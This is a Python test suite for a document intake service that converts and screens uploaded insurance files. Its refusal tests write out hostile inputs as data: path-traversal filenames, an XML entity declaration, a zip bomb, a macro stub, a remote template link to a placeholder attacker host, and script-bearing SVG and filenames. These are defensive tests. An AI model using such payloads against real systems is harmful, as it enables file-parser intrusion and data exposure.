"""Files go in as bytes with a name, and through the real separate process, exactly as in the API."""
import io
from pathlib import Path

import pytest
from openpyxl import load_workbook
from pypdf import PdfReader

from intake import limits, receive
from intake.names import clean, unused

from . import make
from .make import EXE, WORDS

ROWS = [["Schedule of values, insured locations", "Total insured value"], ["Macon", 48_200_000], ["=1+1", "00-4418207"]]


@pytest.fixture
def send(tmp_path):
    def run(*files: tuple[str, bytes]) -> dict[str, bytes]:
        with receive.received(tmp_path, [(n, io.BytesIO(d)) for n, d in files]) as result:
            assert {f.saved_as for f in result.files} == {p.name for p in result.folder.iterdir()}
            saved = {p.name: p.read_bytes() for p in result.folder.iterdir()}
        assert list(tmp_path.iterdir()) == []  # Nothing is left behind
        return saved
    return run


@pytest.fixture
def refused(send, tmp_path):
    def run(name: str, data: bytes, words: str) -> None:
        with pytest.raises(receive.FilesRefused) as e:
            send((name, data))
        assert words in e.value.files[0]["problem"], e.value.files
        assert list(tmp_path.iterdir()) == []
    return run


def cells(data: bytes) -> list[list]:
    return [[c.value for c in row] for row in load_workbook(io.BytesIO(data)).active.iter_rows()]


def words(data: bytes) -> str:
    return "\n".join(p.extract_text() for p in PdfReader(io.BytesIO(data)).pages)


# Files people really send

def test_pdf(send):
    assert WORDS in words(send(("app.pdf", make.pdf()))["app.pdf"])


def test_filled_in_form_fields_become_text(send):
    assert "Calloway Cold Storage" in words(send(("acord.pdf", make.pdf(form="Calloway Cold Storage")))["acord.pdf"])


@pytest.mark.parametrize("name, data, saved", [("photo.jpg", make.picture("HEIF"), "photo.pdf"), ("scan.png", make.picture("JPEG"), "scan.pdf"), ("application", make.pdf(), "application.pdf")])
def test_honest_naming_mistakes_are_accepted(send, name, data, saved):
    assert list(send((name, data))) == [saved]


@pytest.mark.parametrize("name, data, content", [("app.pdf", WORDS.encode(), "a text file"), ("app.docx", make.pdf(), "a PDF"), ("scan.jpg", make.pdf(), "a PDF"), ("sov.xlsx", make.word(WORDS), "a Word file"),
                                                 ("app.exe", make.pdf(), "a PDF"), ("app.pdf", make.msg(WORDS, []), "an email"), ("app.pdf", make.picture("PNG"), "a picture")])
def test_a_name_that_disagrees_with_the_content_is_refused(refused, name, data, content):
    refused(name, data, f"the content is {content}")


def test_what_was_converted_and_left_out_is_reported(tmp_path):
    message = make.eml(attachments=[("photo.jpg", make.picture("JPEG"))])
    logo = b'\n--LOGO\nContent-Type: image/png\nContent-Disposition: inline; filename="logo.png"\nContent-Transfer-Encoding: base64\n\niVBORw0KGgo=\n--LOGO--\n'
    with_logo = b"MIME-Version: 1.0\nSubject: Insurance policy\nContent-Type: multipart/mixed; boundary=LOGO\n\n--LOGO\nContent-Type: text/plain\n\nInsurance policy\n" + logo[1:]
    with receive.received(tmp_path, [("a.eml", io.BytesIO(message)), ("b.eml", io.BytesIO(with_logo))]) as result:
        done = {f.name: f.done for f in result.files}
    assert done == {"a.eml": "Email.", "photo.jpg": "Picture.", "b.eml": "Email. Not used: logo.png."}


def test_xlsx_keeps_values_in_place(send):
    assert cells(send(("sov.xlsx", make.xlsx(ROWS[:2])))["sov.xlsx"]) == ROWS[:2]


def test_xls(send):
    data = (Path(__file__).parent / "files" / "values.xls").read_bytes()
    found = cells(send(("old.xls", data))["old.xlsx"])
    assert found[1] == ["Total insured value", 48_200_000] and found[2][1].isoformat() == "2027-02-01T00:00:00" and found[3][1] == "00-4418207"


def test_csv_reads_plain_numbers_and_leaves_the_rest_as_text(send):
    data = b'Insured location,Total insured value,Zip,FEIN\nMacon,"$48,200,000",02134,00-4418207\n=1+1,2.50,1/2,-5\n'
    assert cells(send(("sov.csv", data))["sov.xlsx"])[1:] == [["Macon", 48_200_000, "02134", "00-4418207"], ["=1+1", 2.5, "1/2", -5]]


def test_docx_with_tables(send):
    text = send(("note.docx", make.word("Insured: Acme", "Policy renewal", table=[["Location", "Value"], ["Macon", "100"]])))["note.txt"].decode()
    assert "Insured: Acme" in text and "Location | Value\nMacon | 100" in text


@pytest.mark.parametrize("kind, name", [("PNG", "a.png"), ("JPEG", "a.jpg"), ("TIFF", "a.tif"), ("HEIF", "a.heic")])
def test_pictures_become_pdf_pages(send, kind, name):
    pages = 3 if kind == "TIFF" else 1
    assert len(PdfReader(io.BytesIO(send((name, make.picture(kind, pages=pages)))["a.pdf"])).pages) == pages


def test_email_and_its_attachments(send):
    saved = send(("fw.eml", make.eml("Please see attached.", [("../../app.pdf", make.pdf()), ("app.pdf", make.pdf())], inner=make.eml("The insured renews in May."))))
    assert sorted(saved) == ["New submission.txt", "app (2).pdf", "app.pdf", "fw.txt"]
    assert "Subject: New submission" in saved["fw.txt"].decode() and "renews in May" in saved["New submission.txt"].decode()


def test_outlook_message_and_its_attachment(send):
    saved = send(("fw.msg", make.msg("Insurance policy renewal", [("app.pdf", make.pdf())])))
    assert sorted(saved) == ["app.pdf", "fw.txt"] and "Insurance policy renewal" in saved["fw.txt"].decode()


def test_a_text_file_that_looks_like_an_email_keeps_its_headers(send):
    data = "From: Dev\nTo: Submissions\nSubject: Insurance\n\nPolicy renewal £5\n"
    assert send(("email.txt", data.encode("cp1252")))["email.txt"].decode() == data


# Hostile, broken or unhelpful files

@pytest.mark.parametrize("name, data, problem", [
    ("app.pdf", EXE, "can't accept this type"),
    ("app.txt", b"\x7fELF\x02\x01\x01\0\0\0", "can't accept this type"),
    ("logo.svg", b"<svg xmlns='http://www.w3.org/2000/svg'><script>insurance policy</script></svg>", "can't accept this type"),
    ("page.txt", b"\n<!DOCTYPE html><html>insurance policy</html>", "can't accept this type"),
    ("a.pdf", b"", "empty"),
    ("a.txt", b"  \n ", "empty"),
    ("files.zip", make.zipped({"app.pdf": make.pdf()}), "one by one"),
    ("a.pdf", make.pdf()[:-600], "damaged"),
    ("a.pdf", b"%PDF-1.7\nnothing here\n%%EOF", "damaged"),
    ("a.pdf", make.locked_pdf(), "password"),
    ("a.pdf", make.pdf(*[WORDS] * (limits.MAX_PAGES + 1)), "more than 60 pages"),
    ("a.png", make.huge_png_header(), "megapixels"),
    ("a.jpg", make.picture("JPEG")[:20_000], "damaged"),
    ("a.png", make.picture("PNG", (40, 40)), "too small"),
    ("a.txt", b"Dear diary, today I went to the sea.", "couldn't find an insurance document"),
    ("a.eml", make.eml(attachments=[("invoice.pdf", EXE)]), "attachment \"invoice.pdf\" was refused"),
    ("a.msg", make.msg(WORDS, [("setup.exe", EXE)]), "attachment \"setup.exe\" was refused"),
    ("a.eml", make.eml(inner=make.eml(inner=make.eml())), "too many emails inside"),
], ids=lambda v: v if isinstance(v, str) and len(v) < 40 else "")
def test_refused(refused, name, data, problem):
    refused(name, data, problem)


BOOK = make.xlsx(ROWS[:2])


@pytest.mark.parametrize("changes, problem", [
    ({"xl/vbaProject.bin": b"macro"}, "macros"),
    ({"xl/worksheets/bomb.xml": b"\0" * 20_000_000}, "couldn't open this file safely"),
    ({"xl/sharedStrings.xml": b'<?xml version="1.0"?><!DOCTYPE x [<!ENTITY a "b">]><sst>&a;</sst>'}, "couldn't open this file safely"),
    ({"xl/sharedStrings.xml": '<?xml version="1.0" encoding="utf-16"?><!DOCTYPE x>'.encode("utf-16")}, "couldn't open this file safely"),
    ({"xl/_rels/x.rels": b'<Relationships><Relationship Id="1" Type="http://x/attachedTemplate" Target="https://evil.example/t" TargetMode="External"/></Relationships>'}, "kept somewhere else"),
    ({"xl/workbook.xml": b"<broken"}, "damaged"),
], ids=["macros", "zip bomb", "entity", "entity in utf-16", "remote template", "broken"])
def test_refused_spreadsheets(refused, changes, problem):
    refused("sov.xlsx", make.repacked(BOOK, changes), problem)


def test_formulas_without_saved_results_are_named(refused):
    refused("sov.xlsx", make.xlsx([*ROWS[:2], ["TOTAL", "=SUM(B2:B2)"]]), "Sheet B3")


def test_a_formula_that_gave_empty_text_is_fine(send):
    saved = make.repacked(BOOK, {"xl/worksheets/sheet1.xml": b'<worksheet xmlns="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><sheetData><row r="1">'
                          b'<c r="A1" t="inlineStr"><is><t>Insured policy</t></is></c><c r="B1" t="str"><f>IF(1,"","")</f><v></v></c><c r="C1"><f>2+3</f><v>5</v></c></row></sheetData></worksheet>'})
    assert cells(send(("sov.xlsx", saved))["sov.xlsx"]) == [["Insured policy", None, 5]]


def test_one_cell_in_the_far_corner_is_refused_quickly(refused):
    refused("sov.xlsx", make.xlsx(ROWS[:2], lambda book: book.active.cell(1_048_576, 16_384, "x")), "too large")


def test_a_file_that_takes_too_long_is_stopped(refused, monkeypatch):
    monkeypatch.setattr(limits, "CHILD_SECONDS", -5)
    refused("app.pdf", make.pdf(), "too large or complicated")


def test_scripts_attached_programs_and_second_formats_are_left_out(send):
    data = make.active_pdf()
    assert b"SCRIPTMARK" in data and b"ZIPMARK" in data
    clean_copy = send(("app.pdf", data))["app.pdf"]
    assert WORDS in words(clean_copy)
    for mark in (b"SCRIPTMARK", b"PROGRAMMARK", b"ZIPMARK", b"/JavaScript", b"/EmbeddedFile", b"PK\x03\x04"):
        assert mark not in clean_copy
    assert not PdfReader(io.BytesIO(clean_copy)).attachments


def test_one_bad_file_refuses_them_all(send):
    with pytest.raises(receive.FilesRefused) as e:
        send(("good.pdf", make.pdf()), ("bad.pdf", EXE), ("empty.pdf", b""))
    assert [f["name"] for f in e.value.files] == ["bad.pdf", "empty.pdf"]


def test_reading_stops_at_the_size_limit(tmp_path):
    class Endless(io.RawIOBase):
        given = 0

        def read(self, size=-1):
            self.given += size
            return b"x" * size

    source = Endless()
    with pytest.raises(receive.FilesRefused, match="too large"), receive.received(tmp_path, [("a.pdf", source)]):
        pass
    assert source.given <= limits.MAX_FILE_BYTES + receive.CHUNK


def test_the_separate_process_has_no_secrets(send, monkeypatch):
    started = {}
    real = receive.subprocess.Popen
    monkeypatch.setenv("DATABASE_URL", "secret")
    monkeypatch.setattr(receive.subprocess, "Popen", lambda *a, **k: started.update(k) or real(*a, **k))
    send(("app.pdf", make.pdf()))
    assert "DATABASE_URL" not in started["env"]


@pytest.mark.parametrize("typed, shown", [("../../etc/passwd", "passwd"), ("C:\\Users\\me\\SOV v2.xlsx", "SOV v2.xlsx"), (".htaccess", "htaccess"), ("a\0b\n<script>.pdf", "a_b_script_.pdf"),
                                          ("", "Unnamed file"), (None, "Unnamed file"), ("..", "Unnamed file"), ("Prämie & Co (1).pdf", "Prämie & Co (1).pdf")])
def test_names(typed, shown):
    assert clean(typed) == shown


def test_long_and_repeated_names():
    assert len(clean("x" * 500 + ".pdf")) == 74
    taken: set[str] = set()
    assert [unused(n, ".pdf", taken) for n in ("a.pdf", "A.jpg", "a.tif")] == ["a.pdf", "A (2).pdf", "a (3).pdf"]
